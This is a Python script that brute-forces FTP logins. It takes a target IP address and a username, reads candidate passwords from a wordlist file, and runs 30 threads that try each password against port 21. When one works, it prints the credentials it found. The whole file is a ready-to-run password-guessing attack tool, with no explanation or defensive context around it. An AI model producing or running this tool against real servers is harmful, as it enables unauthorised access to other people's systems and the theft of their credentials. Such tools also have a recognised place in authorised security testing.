import ftplib
import sys
from threading import Thread 
import queue
from colorama import init, Fore

init()

q = queue.Queue()

n_threads = 30
port = 21

def connect_ftp():
    global q
    while True:
        password = q.get()
        server = ftplib.FTP()
        print(f'[!] Trying: {password}')
        try:
            server.connect(host, port, timeout=5)
            server.login(user, password)
        except ftplib.error_perm:
            pass
        else:
            print(f"{Fore.GREEN}[+] Found credentials: ")
            print(f"\tHost: {host}")
            print(f"\tUser: {user}")
            print(f'\tPassword: {password}{Fore.RESET}')

            with q.mutex:
                q.queue.clear()
                q.all_tasks_done.notify_all()
                q.unfinished_tasks = 0
        finally:
            q.task_done()
        

if __name__ == '__main__':
    host = input("Enter the IP Address: ")
    user = input("Enter the username: ")
    try:
        with open("wordlist.txt") as f:
            passwords = f.read().strip().split('\n')
    except FileNotFoundError:
        print("[-] wordlist.txt file not found!")
        sys.exit(1)
        
    print('[+] Passwords to try: ', len(passwords))    
    
    for password in passwords:
        q.put(password)

    for t in range(n_threads):
        thread = Thread(target=connect_ftp)
        thread.daemon = True
        thread.start()

    q.join()
    print("[!] Brute force completed.")